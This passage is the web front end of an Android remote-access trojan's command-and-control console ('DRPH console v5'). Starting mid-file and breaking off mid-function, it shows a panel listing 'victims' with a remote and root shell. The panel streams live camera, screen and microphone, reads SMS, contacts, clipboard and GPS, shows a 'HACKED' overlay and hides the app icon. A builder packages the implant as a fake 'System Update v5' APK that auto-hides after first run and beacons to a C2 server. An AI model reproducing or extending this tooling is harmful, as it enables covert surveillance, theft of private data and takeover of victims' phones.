    <path d="M59 90 L47 84 L57 95 Z" fill="#450a0a" stroke="#7f1d1d" stroke-width="0.8"/>
    <path d="M61 102 L73 96 L62 108 Z" fill="#450a0a" stroke="#7f1d1d" stroke-width="0.8"/>
    <path d="M59 114 L48 111 L58 119 Z" fill="#450a0a" stroke="#7f1d1d" stroke-width="0.8"/>
    <!-- Dark withered leaves -->
    <path d="M59 96 C44 92 34 82 32 74 C42 75 52 82 59 92 Z" fill="#141e16" stroke="#2f0d12" stroke-width="1"/>
    <path d="M61 106 C76 101 86 92 88 83 C78 85 68 92 61 102 Z" fill="#111a13" stroke="#2f0d12" stroke-width="1"/>
    <!-- Jagged outer petals -->
    <path d="M60 12 C42 10 26 24 24 42 C22 57 35 72 60 76 C85 72 98 57 96 42 C94 24 78 10 60 12 Z" fill="url(#rgOuter)" stroke="#090102" stroke-width="1.5"/>
    <path d="M26 36 C16 42 18 58 30 66 C38 71 48 73 56 72 C42 62 34 48 26 36 Z" fill="#5c0b14" stroke="#140204" stroke-width="1.2"/>
    <path d="M94 36 C104 42 102 58 90 66 C82 71 72 73 64 72 C78 62 86 48 94 36 Z" fill="#5c0b14" stroke="#140204" stroke-width="1.2"/>
    <!-- Curled mid petals with sharp tips -->
    <path d="M60 18 C46 18 35 29 36 44 C37 58 48 68 60 70 C72 68 83 58 84 44 C85 29 74 18 60 18 Z" fill="url(#rgMid)" stroke="#190205" stroke-width="1.4"/>
    <path d="M40 24 C34 34 38 52 54 62 C44 50 44 36 52 24 Z" fill="#dc2626" opacity="0.55"/>
    <path d="M80 24 C86 34 82 52 66 62 C76 50 76 36 68 24 Z" fill="#991b1b" opacity="0.65"/>
    <!-- Inner abyssal spiral -->
    <path d="M60 25 C50 25 44 33 45 43 C46 53 53 59 60 60 C67 59 74 53 75 43 C76 33 70 25 60 25 Z" fill="url(#rgCore)" stroke="#0a0102" stroke-width="1.3"/>
    <path d="M60 32 C54 32 51 37 52 43 C53 48 57 51 61 50 C66 49 68 44 66 39 C64 35 59 35 57 39 C56 42 59 44 61 42" stroke="#ef4444" stroke-width="1.6" stroke-linecap="round" fill="none"/>
    <circle cx="60" cy="41" r="2.5" fill="#090102"/>
    <!-- Blood drip -->
    <path class="rose-drip" d="M49 69 C49 74 46 77 49 80 C52 77 49 74 49 69 Z" fill="#dc2626"/>
    <path class="rose-drip" style="animation-delay:1.1s" d="M73 66 C73 71 70 74 73 77 C76 74 73 71 73 66 Z" fill="#b91c1c"/>
  </svg>
  <div class="rose-label">DRPH // LOADING</div>
  <div class="rose-sub">establishing uplink</div>
</div>
<script>window.addEventListener('load',()=>setTimeout(()=>document.getElementById('rose-loader')?.classList.add('hide'),650));</script>
<div class="topbar">
  <div class="brand"><span class="name">DRPH</span><span class="ver">console v5</span></div>
  <div class="conn">
    <input class="url" id="srv" placeholder="https://your-server.example">
    <input class="token" id="tok" placeholder="admin token">
    <button class="ghost sm" onclick="connect()">connect</button>
    <button class="ghost sm" onclick="openBuild()">build</button>
  </div>
  <div class="status-pill" id="status"><span class="dot"></span><span id="status-txt">offline</span></div>
</div>
<div class="mob-nav" id="mob-nav">
  <button class="active" data-mob="devices" onclick="setMobView('devices')">devices</button>
  <button data-mob="files" onclick="setMobView('files')">files</button>
  <button data-mob="console" onclick="setMobView('console')">console</button>
</div>

<div class="main">
  <div class="rail rail-victims">
    <div class="section-label">
      <span>devices <span class="count" id="vcount">0</span></span>
      <div class="actions"><button onclick="refreshVictims()">refresh</button></div>
    </div>
    <div class="scroll"><div class="victims" id="victims"><div class="empty-hint">not connected</div></div></div>
  </div>

  <div class="rail rail-files">
    <div class="section-label"><span>files</span>
      <div class="actions">
        <button onclick="refreshFiles()" title="refresh">↻</button>
        <button onclick="triggerUpload()" title="upload">↑ up</button>
        <button onclick="createFile()" title="new file">+ file</button>
        <button onclick="createDir()" title="new folder">+ dir</button>
        <button onclick="runCmd('__files_prompt__')" title="all-files">all</button>
      </div>
    </div>
    <div class="files-banner" id="files-banner"></div>
    <div class="path-bar">
      <input id="path" value="/storage/emulated/0" onkeydown="if(event.key==='Enter')cd(this.value)">
      <button onclick="cd(document.getElementById('path').value)">go</button>
      <button onclick="parentDir()">↑</button>
    </div>
    <div class="shortcut-row">
      <button onclick="cd('/storage/emulated/0')">/0</button>
      <button onclick="cd('/storage/emulated/0/DCIM/Camera')">DCIM/Camera</button>
      <button onclick="cd('/storage/emulated/0/Download')">Download</button>
      <button onclick="cd('/sdcard')">/sdcard</button>
      <button onclick="cd('/')">/</button>
    </div>
    <div class="scroll"><div class="files" id="files"><div class="empty-hint">select a device first</div></div></div>
    <input type="file" id="upload-input" multiple style="display:none" onchange="handleUpload(this)">
  </div>

  <div class="content">
    <div class="tabs">
      <button class="tab active" data-tab="shell" onclick="showTab('shell')">shell</button>
      <button class="tab" data-tab="camera" onclick="showTab('camera')">camera</button>
      <button class="tab" data-tab="ctl" onclick="showTab('ctl')">controls</button>
      <button class="tab" data-tab="sms" onclick="showTab('sms')">sms</button>
      <button class="tab" data-tab="graph" onclick="showTab('graph')">graph</button>
    </div>

    <div class="tab-pane active" id="pane-shell">
      <div class="ctl-row">
        <button class="ghost sm" onclick="runCmd('__version__')">version</button>
        <button class="ghost sm" onclick="runCmd('__diag__')">diag</button>
        <button class="ghost sm" onclick="runCmd('__info__')">info</button>
        <button class="ghost sm" onclick="runCmd('__clip__')">clipboard</button>
        <button class="ghost sm" onclick="runCmd('__apps__')">apps</button>
        <button class="ghost sm" onclick="runCmd('__sms__ 30')">sms</button>
        <button class="ghost sm" onclick="runCmd('__contacts__')">contacts</button>
        <button class="ghost sm" onclick="runCmd('__ping__')">ping</button>
        <button class="ghost sm" onclick="runCmd('df -h')">storage</button>
        <button class="ghost sm" onclick="runCmd('dumpsys battery | grep -E \"level|status|temp\"')">battery</button>
        <button class="ghost sm" onclick="runCmd('ps -A | head -n 25')">procs</button>
        <button class="ghost sm" onclick="runCmd('ip addr show | grep inet')">net</button>
        <button class="ghost sm" onclick="document.getElementById('out').innerHTML=''">clear</button>
        <button class="ghost sm" id="root-toggle" onclick="toggleRootShell()">root: off</button>
      </div>
      <div class="shell">
        <div class="shell-out" id="out"></div>
        <div class="shell-in">
          <div class="prompt-top" id="prompt-top"></div>
          <div class="prompt-row">
            <span class="prompt" id="prompt-bot"></span>
            <input id="cmdline" placeholder="command…" autocomplete="off">
          </div>
        </div>
      </div>
    </div>

    <div class="tab-pane" id="pane-camera">
      <div class="cam-controls">
        <div class="group"><label>batch</label>
          <select id="cam-batch">
            <option value="12" selected>12 (live + smooth)</option>
            <option value="20">20</option>
            <option value="30">30 (smooth)</option>
            <option value="60">60</option>
            <option value="120">120 (max)</option>
          </select>
        </div>
        <div class="group"><label>fps</label>
          <select id="cam-fps">
            <option value="15">15</option>
            <option value="20">20</option>
            <option value="25">25</option>
            <option value="30">30</option>
            <option value="60" selected>60</option>
          </select>
        </div>
        <div class="group"><label>quality</label><input type="number" id="cam-q" value="52" min="10" max="95" style="width:56px"><button class="ghost sm" onclick="runCmd('__camquality__ '+document.getElementById('cam-q').value)">set</button></div>
        <button class="ghost sm" onclick="camStartSmooth(0)">rear only</button>
        <button class="ghost sm" onclick="camStartSmooth(1)">front only</button>
        <button class="ghost sm" onclick="screenStart()">screen</button>
        <button class="ghost sm" onclick="screenStop()">stop screen</button>
        <button class="ghost sm" onclick="runCmd('__screenprompt__')">grant screen</button>
        <button class="ghost sm" onclick="camStartSmoothBoth()">start both</button>
        <button class="danger sm" onclick="camStopAll()">force off</button>
        <div class="group" style="margin-left:auto">
          <span>torch</span>
          <button class="sm gr" onclick="runCmd('__torch_on__')">on</button>
          <button class="sm ghost" onclick="runCmd('__torch_off__')">off</button>
        </div>
      </div>
      <div class="cam-controls">
        <button class="ghost sm" onclick="audioStart()">▶ start mic</button>
        <button class="ghost sm" onclick="audioStop()">■ stop mic</button>
        <span style="font-size:11px;color:var(--txu);margin-left:auto">mic and camera share the C2 queue — one at a time is smoother</span>
      </div>
      <div class="cam-dual">
        <div class="cam-panel">
          <div class="cam-panel-hdr"><span>rear</span><span class="cam-hdr-r"><span class="st" id="cam0-st">idle</span><button class="cam-fs-btn" onclick="camFullscreen(0)" title="fullscreen">⛶ full</button></span></div>
          <div class="cam-view" ondblclick="camFullscreen(0)"><img id="cam0-img" alt=""><div class="warm" id="cam0-warm">press start</div></div>
        </div>
        <div class="cam-panel">
          <div class="cam-panel-hdr"><span>front</span><span class="cam-hdr-r"><span class="st" id="cam1-st">idle</span><button class="cam-fs-btn" onclick="camFullscreen(1)" title="fullscreen">⛶ full</button></span></div>
          <div class="cam-view" ondblclick="camFullscreen(1)"><img id="cam1-img" alt=""><div class="warm" id="cam1-warm">press start</div></div>
        </div>
        <div class="cam-panel">
          <div class="cam-panel-hdr"><span>screen</span><span class="cam-hdr-r"><span class="st" id="camscreen-st">idle</span><button class="cam-fs-btn" onclick="camFullscreen('screen')" title="fullscreen">⛶ full</button></span></div>
          <div class="cam-view" ondblclick="camFullscreen('screen')"><img id="camscreen-img" alt="" draggable="false"><div class="warm" id="camscreen-warm">press screen</div></div>
          <div class="cam-screen-bar">
            <button class="ghost sm" id="scr-touch-btn" onclick="toggleScreenTouch()">touch: off</button>
            <button class="ghost sm" onclick="sendNav('back')">◀</button>
            <button class="ghost sm" onclick="sendNav('home')">●</button>
            <button class="ghost sm" onclick="sendNav('recents')">■</button>
            <button class="ghost sm" onclick="showTab('ctl');loadApps()">apps</button>
          </div>
        </div>
      </div>
      <div id="cam-fs">
        <div class="fs-top">
          <span class="fs-title" id="cam-fs-title">camera</span>
          <div class="ctl-row" style="margin:0;gap:6px">
            <span class="st" id="cam-fs-st" style="font-family:ui-monospace,monospace;font-size:11px;color:var(--txm)">idle</span>
            <button class="ghost sm" onclick="camFsNative()">⛶ monitor full</button>
            <button class="danger sm" onclick="camFsClose()">✕ close</button>
          </div>
        </div>
        <div class="fs-stage">
          <img id="cam-fs-img" alt="" draggable="false">
          <div id="cam-fs-apps">
            <div style="display:flex;gap:6px;padding:8px;border-bottom:1px solid var(--bd)">
              <input id="fs-app-filter" placeholder="search apps…" style="flex:1;min-width:0" oninput="renderAppLists()">
              <button class="sm" onclick="loadApps()">↻</button>
              <button class="ghost sm" onclick="toggleFsApps(false)">✕</button>
            </div>
            <div class="app-list" id="fs-app-list" style="padding:8px"></div>
          </div>
        </div>
        <div class="fs-bot">
          <button class="sm" id="fs-touch-btn" onclick="toggleScreenTouch()">touch: on</button>
          <button class="ghost sm" onclick="sendNav('back')">◀ back</button>
          <button class="ghost sm" onclick="sendNav('home')">● home</button>
          <button class="ghost sm" onclick="sendNav('recents')">■ recents</button>
          <button class="ghost sm" onclick="sendNav('notifications')">🔔 notifs</button>
          <input id="fs-text-in" placeholder="type on phone…" style="width:160px" onkeydown="if(event.key==='Enter')sendRemoteText('fs-text-in')">
          <button class="ghost sm" onclick="sendRemoteText('fs-text-in')">send</button>
          <button class="sm" onclick="toggleFsApps()">📱 apps</button>
          <button class="ghost sm" onclick="runCmd('__a11y_prompt__')" title="enable accessibility for touch">⚙ a11y</button>
        </div>
      </div>
      <audio id="audio-el" autoplay></audio>
    </div>

    <div class="tab-pane" id="pane-ctl">
      <div class="ctl-card">
        <div class="ctl-section-hdr">phone remote control &amp; app launcher</div>
        <div class="ctl-row">
          <button class="sm" onclick="sendNav('back')">◀ back</button>
          <button class="sm" onclick="sendNav('home')">● home</button>
          <button class="sm" onclick="sendNav('recents')">■ recents</button>
          <button class="ghost sm" onclick="sendNav('notifications')">🔔 notifs</button>
          <button class="ghost sm" onclick="sendNav('quicksettings')">⚙ quick settings</button>
          <button class="ghost sm" onclick="runCmd('__a11y_state__')">check a11y</button>
          <button class="ghost sm" onclick="runCmd('__a11y_prompt__')">enable a11y</button>
        </div>
        <div class="ctl-row">
          <input id="ctl-text-in" placeholder="type text into focused phone input…" style="flex:1;min-width:160px" onkeydown="if(event.key==='Enter')sendRemoteText('ctl-text-in')">
          <button class="sm" onclick="sendRemoteText('ctl-text-in')">send text</button>
        </div>
        <div class="ctl-row">
          <button onclick="loadApps()">load installed apps</button>
          <input id="ctl-app-filter" placeholder="filter apps by name or package…" style="flex:1;min-width:160px" oninput="renderAppLists()">
        </div>
        <div class="ctl-readout" id="ctl-apps-st">apps: click "load installed apps" to browse &amp; launch</div>
        <div class="app-list" id="ctl-app-list"></div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">gps live location &amp; network</div>
        <div class="ctl-row">
          <button onclick="fetchLoc()">get live gps</button>
          <button class="ghost" onclick="fetchNet()">network info</button>
          <button class="ghost" onclick="showTab('sms');loadSms()">recent sms</button>
        </div>
        <div class="ctl-readout" id="ctl-loc">gps: idle</div>
        <div class="ctl-readout" id="ctl-net">net: idle</div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">brightness &amp; volume</div>
        <div class="ctl-row">
          <span style="min-width:82px;color:var(--txm)">brightness</span>
          <input type="range" id="ctl-bri" min="0" max="255" value="140" style="flex:1;min-width:120px" oninput="$('ctl-bri-v').textContent=this.value">
          <span id="ctl-bri-v" style="min-width:30px;color:var(--gr)">140</span>
          <button class="sm" onclick="runCmd('__brightness__ '+$('ctl-bri').value)">apply</button>
        </div>
        <div class="ctl-row">
          <span style="min-width:82px;color:var(--txm)">media vol</span>
          <input type="range" id="ctl-vol-media" min="0" max="100" value="50" style="flex:1;min-width:120px" oninput="$('ctl-vol-mv').textContent=this.value+'%'">
          <span id="ctl-vol-mv" style="min-width:36px;color:var(--gr)">50%</span>
          <button class="sm" onclick="setVol('media',$('ctl-vol-media').value)">set</button>
        </div>
        <div class="ctl-row">
          <span style="min-width:82px;color:var(--txm)">ring vol</span>
          <input type="range" id="ctl-vol-ring" min="0" max="100" value="50" style="flex:1;min-width:120px" oninput="$('ctl-vol-rv').textContent=this.value+'%'">
          <span id="ctl-vol-rv" style="min-width:36px;color:var(--gr)">50%</span>
          <button class="sm" onclick="setVol('ring',$('ctl-vol-ring').value)">set</button>
        </div>
        <div class="ctl-row">
          <button class="ghost sm" onclick="fetchVol()">refresh levels</button>
          <button class="ghost sm" onclick="setRinger('normal')">ringer: normal</button>
          <button class="ghost sm" onclick="setRinger('vibrate')">vibrate</button>
          <button class="ghost sm" onclick="setRinger('silent')">silent</button>
        </div>
        <div class="ctl-readout" id="ctl-vol">vol: idle</div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">clipboard</div>
        <div class="ctl-row">
          <button class="sm" onclick="readClip()">read clipboard</button>
          <input id="ctl-clip-in" placeholder="text to copy to device…" style="flex:1;min-width:140px">
          <button class="ghost sm" onclick="writeClip()">set clipboard</button>
        </div>
        <div class="ctl-readout" id="ctl-clip">clipboard: idle</div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">find phone (horn)</div>
        <div class="ctl-row">
          <button onclick="runCmd('__horn__')">horn 30s</button>
          <button class="ghost" onclick="runCmd('__horn__ 5')">honk 5s</button>
          <button class="ghost" onclick="runCmd('__horn_off__')">stop horn</button>
          <button onclick="runCmd('__horn__');runCmd('__vibrate__');runCmd('__torch_on__')">find: horn + buzz + flash</button>
          <button class="ghost" onclick="runCmd('__horn_off__');runCmd('__vibrate_off__');runCmd('__torch_off__')">stop all</button>
        </div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">vibrate &amp; power</div>
        <div class="ctl-row">
          <button onclick="runCmd('__vibrate__')">vibrate loop</button>
          <button class="ghost" onclick="runCmd('__vibrate__ 800')">buzz 800ms</button>
          <button class="ghost" onclick="runCmd('__vibrate_off__')">vibrate off</button>
          <button onclick="runCmd('__screenoff__')">screen off</button>
          <button class="ghost" onclick="runCmd('__screenon__')">screen on</button>
          <button class="ghost" onclick="runCmd('__lock__')">lock (admin)</button>
          <button class="danger" onclick="if(confirm('reboot device?'))runCmd('__reboot__')">reboot</button>
          <button class="danger" onclick="if(confirm('power off device?'))runCmd('__poweroff__')">power off</button>
        </div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">custom message overlay</div>
        <div class="ctl-row">
          <input id="msg-title" placeholder="title" value="HACKED" style="flex:1;min-width:140px">
          <input id="msg-sub" placeholder="sub line" value="[ ALL YOUR FILES ARE BELONG TO US ]" style="flex:1;min-width:140px">
          <input id="msg-foot" placeholder="footer" value="// SYSTEM COMPROMISED //" style="flex:1;min-width:140px">
        </div>
        <div class="ctl-row">
          <button onclick="showMsg()">show message</button>
          <button class="ghost" onclick="runCmd('__overlay_off__')">clear overlay</button>
          <button class="ghost" onclick="runCmd('__overlay_prompt__')">grant overlay</button>
        </div>
      </div>
      <div class="ctl-card">
        <div class="ctl-section-hdr">app update, launcher &amp; permissions</div>
        <div class="ctl-row">
          <input id="ctl-upd-url" placeholder="https://.../drph-v5.apk" style="flex:1;min-width:160px">
          <button class="sm" onclick="if($('ctl-upd-url').value.trim())runCmd('__update__ '+$('ctl-upd-url').value.trim())">update apk</button>
        </div>
        <div class="ctl-row">
          <button class="ghost sm" onclick="runCmd('__launcher_on__')">show icon</button>
          <button class="ghost sm" onclick="runCmd('__launcher_off__')">hide icon</button>
          <button class="ghost sm" onclick="runCmd('__files_prompt__')">all-files</button>
          <button class="ghost sm" onclick="runCmd('__adminprompt__')">device admin</button>
          <button class="ghost sm" onclick="runCmd('__writesettings_prompt__')">write settings</button>
          <button class="ghost sm" onclick="runCmd('__install_prompt__')">install apk</button>
        </div>
      </div>
    </div>

    <div class="tab-pane" id="pane-sms">
      <div class="ctl-row" style="margin-bottom:10px;gap:8px;flex-wrap:wrap">
        <select id="sms-limit" style="min-width:90px">
          <option value="30">last 30</option>
          <option value="50" selected>last 50</option>
          <option value="100">last 100</option>
          <option value="200">last 200</option>
        </select>
        <input id="sms-filter" placeholder="filter sender or text…" style="flex:1;min-width:160px" oninput="renderSms()">
        <button class="ghost sm" id="sms-unread-btn" onclick="toggleSmsUnread()">unread: off</button>
        <button class="ghost sm" id="sms-order-btn" onclick="toggleSmsOrder()">order: oldest ↑ → recent ↓</button>
        <button class="sm" onclick="loadSms()">refresh</button>
      </div>
      <div class="ctl-readout" id="sms-status" style="margin-bottom:8px">sms: select a device and click refresh</div>
      <div id="sms-list" style="flex:1;overflow-y:auto;display:flex;flex-direction:column;gap:8px;padding-right:4px;max-height:calc(100vh - 220px)"></div>
    </div>

    <div class="tab-pane" id="pane-graph">
      <div class="graph-wrap">
        <div class="graph-canvas-wrap">
          <canvas id="net-graph"></canvas>
        </div>
        <div class="graph-meta">
          <div class="kv"><span class="k">online</span><span class="v online" id="g-online">0</span></div>
          <div class="sep">·</div>
          <div class="kv"><span class="k">idle</span><span class="v idle" id="g-idle">0</span></div>
          <div class="sep">·</div>
          <div class="kv"><span class="k">offline</span><span class="v offline" id="g-offline">0</span></div>
          <div class="sep">·</div>
          <div class="kv"><span class="k">victim</span><span class="v" id="g-victim">none</span></div>
          <div style="margin-left:auto;color:var(--txu)">click any device node to select · send a command to see packets flow</div>
        </div>
      </div>
    </div>
  </div>
</div>

<div id="viewer">
  <div class="bar">
    <button class="sm" onclick="viewer.close()">✕ close</button>
    <span class="nm" id="viewer-nm">—</span>
    <span class="idx" id="viewer-idx">0 / 0</span>
  </div>
  <button class="nav prev" onclick="viewer.prev()">‹</button>
  <button class="nav next" onclick="viewer.next()">›</button>
  <div class="body" id="viewer-body"></div>
  <div class="hint">← → to navigate · esc to close</div>
</div>

<div id="build">
  <div class="box">
    <div class="hd"><span>build apk — v5</span><button class="ghost sm" onclick="closeBuild()">✕</button></div>
    <div class="warn">Installs as <code>com.drph.client.v5</code>. Launcher icon auto-hides after first run. Uninstall via Settings &gt; Apps.</div>
    <div class="bd">
      <label>server url</label>
      <input id="b-url" placeholder="https://your-c2.example">
      <label>beacon token</label>
      <input id="b-token" placeholder="token">
      <label>app name</label>
      <input id="b-name" value="System Update v5">
      <label>icon (png, optional)</label>
      <input type="file" id="b-icon" accept="image/png">
      <label>pad apk to size (MB, 0 = off)</label>
      <input id="b-pad" type="number" value="0" min="0">
    </div>
    <div class="log" id="b-log">idle</div>
    <div class="ft">
      <button class="ghost" onclick="closeBuild()">cancel</button>
      <button id="b-go" onclick="startBuild()">build</button>
      <a id="b-dl" href="/api/download" style="display:none"><button class="gr">download apk</button></a>
    </div>
  </div>
</div>

<div class="toast" id="toast"></div>
<div class="upbar" id="upbar" style="display:none"><div class="fill" id="upfill"></div></div>

<script>
const EXPECTED_VERSION = 'drph-client-5';
const state = {
  server: localStorage.getItem('drph_srv') || '',
  admin:  localStorage.getItem('drph_tok') || '',
  selectedVid: null,
  victims: [],
  cwd: '/storage/emulated/0',
  files: [],
  beaconVersion: null,
  camStreaming: { 0: false, 1: false },
  camRetries: { 0: 0, 1: 0 },
  audioStreaming: false,
  rootShell: false,
};

const $ = id => document.getElementById(id);
const esc = s => (s==null?'':String(s)).replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
function stripPathQuotes(s) {
  if (s == null) return '';
  s = String(s).trim();
  for (let i=0;i<8&&s.length>=2;i++){const a=s[0],b=s[s.length-1];if((a==='"'&&b==='"')||(a==="'"&&b==="'"))s=s.slice(1,-1).trim();else break;}
  return s;
}
function smartQuote(p){const s=String(p);return /\s/.test(s)?'"'+s.replace(/\\/g,'\\\\').replace(/"/g,'\\"')+'"':s;}
function cleanCwd(){const f=stripPathQuotes(state.cwd);if(f!==state.cwd){state.cwd=f;const p=$('path');if(p)p.value=f;}}

function toast(msg){const t=$('toast');t.textContent=msg;t.classList.add('show');clearTimeout(toast._t);toast._t=setTimeout(()=>t.classList.remove('show'),1800);}

async function api(path, body){
  const r = await fetch(path, { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(body) });
  if (!r.ok) throw new Error('http ' + r.status);
  return await r.json();
}
function unwrap(r){
  if (r == null) return { ok:false, out:'', err:'null' };
  if (typeof r === 'string') return { ok:true, out:r };
  if (typeof r !== 'object') return { ok:false, out:'', err:String(r) };
  if (typeof r.out === 'string') return { ok: r.ok !== false, out: r.out, err: r.err || r.error };
  for (const key of ['result','data','response','payload','res']) {
    const v = r[key];
    if (v && typeof v === 'object' && typeof v.out === 'string') return { ok: v.ok !== false && r.ok !== false, out: v.out, err: v.err || v.error || r.err || r.error };
    if (typeof v === 'string' && v.length) return { ok: r.ok !== false, out: v, err: r.err || r.error };
  }
  if (r.err || r.error || r.message) return { ok:false, out:'', err: r.err || r.error || r.message };
  return { ok:false, out:'', err:'unexpected envelope' };
}
async function sendCmd(cmd){
  if (!state.selectedVid) return { ok:false, out:'', err:'no device selected' };
  if (!state.server || !state.admin) return { ok:false, out:'', err:'not connected' };
  if (window.graph && graph.fireCommand) graph.fireCommand('send');
  try {
    const r = await api('/api/cmd', { server: state.server, admin: state.admin, vid: state.selectedVid, cmd });
    if (window.graph && graph.fireCommand) graph.fireCommand('reply');
    return unwrap(r);
  } catch (e) {
    if (window.graph && graph.fireCommand) graph.fireCommand('reply');
    return { ok:false, out:'', err: e.message };
  }
}

function connect(){
  const s = $('srv').value.trim().replace(/\/$/, '');
  const t = $('tok').value.trim();
  if (!s || !t) { toast('server + token required'); return; }
  state.server = s; state.admin = t;
  localStorage.setItem('drph_srv', s);
  localStorage.setItem('drph_tok', t);
  fetch('/api/session', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({server:s,admin:t}) }).catch(()=>{});
  refreshVictims();
}
function dedupeVictims(list){
  if (!Array.isArray(list)) return [];
  const byVid = new Map();
  for (const v of list) {
    if (!v || !v.vid) continue;
    const prev = byVid.get(v.vid);
    if (!prev || (v.last_seen || 0) > (prev.last_seen || 0)) byVid.set(v.vid, v);
  }
  const byHw = new Map();
  for (const v of byVid.values()) {
    const hw = [v.hostname || '', v.machine || '', v.os || ''].join('|');
    const key = (hw !== '||') ? hw : v.vid;
    const prev = byHw.get(key);
    if (!prev || (v.last_seen || 0) > (prev.last_seen || 0) || v.vid === state.selectedVid) {
      if (prev && prev.vid === state.selectedVid && (prev.last_seen || 0) >= (v.last_seen || 0)) continue;
      byHw.set(key, v);
    }
  }
  return Array.from(byHw.values()).sort((a, b) => (b.last_seen || 0) - (a.last_seen || 0));
}
async function refreshVictims(){
  if (!state.server || !state.admin) return;
  try {
    const r = await api('/api/victims', { server: state.server, admin: state.admin });
    const list = Array.isArray(r) ? r : ((r && (r.victims || r.data || r.result)) || []);
    state.victims = dedupeVictims(list);
    renderVictims(); updateGraphSummary(); updateStatusPill();
    if (window.graph && graph.layout) graph.layout();
  } catch (e) {
    $('status').classList.remove('connected','old');
    $('status-txt').textContent = 'offline';
  }
}
function updateStatusPill(){
  const el = $('status'); el.classList.remove('connected','old');
  const n = state.victims.length;
  const v = state.beaconVersion;
  if (v === 'old') { el.classList.add('old'); $('status-txt').textContent = `online · ${n} · OLD`; return; }
  if (v === EXPECTED_VERSION) { el.classList.add('connected'); $('status-txt').textContent = `online · ${n} · v5`; return; }
  el.classList.add('connected'); $('status-txt').textContent = `online · ${n}`;
}
function renderVictims(){
  const el = $('victims'); $('vcount').textContent = state.victims.length;
  if (!state.victims.length) { el.innerHTML = '<div class="empty-hint">no devices</div>'; return; }
  const now = Date.now() / 1000;
  el.innerHTML = state.victims.map(v => {
    const age = v.last_seen ? Math.max(0, Math.floor(now - v.last_seen)) : -1;
    const cls = (age >= 0 && age < 10) ? 'online' : (age >= 0 && age < 60 ? 'idle' : 'offline');
    const ageTxt = age < 0 ? '?' : (age < 60 ? age + 's' : Math.floor(age/60) + 'm');
    const sel = state.selectedVid === v.vid ? 'selected' : '';
    const ver = v.version ? ' · ' + v.version.replace('drph-client-','v') : '';
    return `<div class="victim ${cls} ${sel}" data-vid="${esc(v.vid)}" onclick="selectVictim('${esc(v.vid)}')">
      <span class="v-dot"></span>
      <div class="v-body">
        <div class="v-host">${esc(v.hostname || v.vid)}</div>
        <div class="v-sub">${esc(v.os || '')} · ${esc(v.machine || '')}${esc(ver)}</div>
      </div>
      <span class="v-age">${ageTxt}</span>
    </div>`;
  }).join('');
}
async function selectVictim(vid){
  state.selectedVid = vid; state.beaconVersion = null;
  renderVictims(); updateGraphSummary(); renderPrompt();
  if (window.graph && graph.layout) graph.layout();
  if (window.innerWidth <= 900) setMobView('console');
  await syncPwd(); await queryVersion(); await refreshFiles();
  $('out').innerHTML = '';
}
function setMobView(v){
  document.body.setAttribute('data-mob', v);
  document.querySelectorAll('#mob-nav button').forEach(b => b.classList.toggle('active', b.dataset.mob === v));
  if (v === 'console' && window.graph && graph.resize) graph.resize();
}
function updateGraphSummary(){
  const now = Date.now() / 1000;
  let on=0, idle=0, off=0;
  state.victims.forEach(v => { const age = v.last_seen ? Math.max(0, Math.floor(now - v.last_seen)) : -1; if (age >= 0 && age < 10) on++; else if (age >= 0 && age < 60) idle++; else off++; });
  const set = (id, val) => { const e = $(id); if (e) e.textContent = val; };
  set('g-online', on); set('g-idle', idle); set('g-offline', off);
  const v = state.victims.find(x => x.vid === state.selectedVid);
  set('g-victim', v ? (v.hostname || v.vid) : 'none');
}
async function queryVersion(){
  if (!state.selectedVid) return;
  try {
    const r = await sendCmd('__version__');
    const t = (r.out || '').trim();
    if (t.startsWith('drph-client-')) state.beaconVersion = t;
    else if (t.includes('not found') || t.includes('inaccessible')) state.beaconVersion = 'old';
  } catch (e) {}
  updateStatusPill();
}
async function syncPwd(){
  if (!state.selectedVid) return;
  try { const r = await sendCmd('__pwd__'); if (r && r.out && r.out.trim().startsWith('/')) { state.cwd = stripPathQuotes(r.out); $('path').value = state.cwd; renderPrompt(); } } catch (e) {}
}
function shellPromptParts(){
  const v = state.victims.find(x => x.vid === state.selectedVid);
  const host = (v && (v.hostname || v.vid)) ? String(v.hostname || v.vid) : 'c3-shell';
  const usr = state.rootShell ? 'root' : 'shell';
  const sym = state.rootShell ? '#' : '$';
  const uCls = state.rootShell ? 'kali-usr root' : 'kali-usr';
  const sCls = state.rootShell ? 'kali-sym root' : 'kali-sym';
  const cwd = state.cwd || '/';
  const top = `<span class="kali-br">┌──(</span><span class="${uCls}">${esc(usr)}㉿${esc(host)}</span><span class="kali-br">)-[</span><span class="kali-path">${esc(cwd)}</span><span class="kali-br">]</span>`;
  const bot = `<span class="kali-br">└─</span><span class="${sCls}">${sym}</span> `;
  return { top, bot };
}
function renderPrompt(){
  const t = $('prompt-top'), b = $('prompt-bot');
  if (!t || !b) return;
  const p = shellPromptParts();
  t.innerHTML = p.top;
  b.innerHTML = p.bot;
}
function toggleRootShell(){
  state.rootShell = !state.rootShell;
  const btn = $('root-toggle');
  if (btn) {
    btn.textContent = state.rootShell ? 'root: on' : 'root: off';
    btn.classList.toggle('active', state.rootShell);
  }
  renderPrompt();
}

$('cmdline').addEventListener('keydown', async e => {
  if (e.key !== 'Enter') return;
  const cmd = e.target.value; e.target.value = '';
  await runCmd(cmd);
});
async function runCmd(cmd){
  if (!state.selectedVid) { toast('select a device'); return; }
  const trimmed = cmd.trim();
  if (!trimmed) return;
  const out = $('out');
  const pHtml = shellPromptParts();
  const cmdEl = document.createElement('div');
  cmdEl.className = 'ln cmd';
  cmdEl.innerHTML = `${pHtml.top}\n${pHtml.bot}${esc(cmd)}`;
  out.appendChild(cmdEl);
  out.scrollTop = out.scrollHeight;
  const p = appendOut('…', 'pending');
  const isBuiltin = trimmed.startsWith('__') || trimmed === 'cd' || trimmed.startsWith('cd ') || trimmed === 'ls' || trimmed.startsWith('ls ');
  const wireCmd = (state.rootShell && !isBuiltin) ? ('__su__ ' + cmd) : cmd;
  const r = await sendCmd(wireCmd);
  p.remove();
  if (r.out) appendOut(r.out, r.ok === false ? 'err' : '');
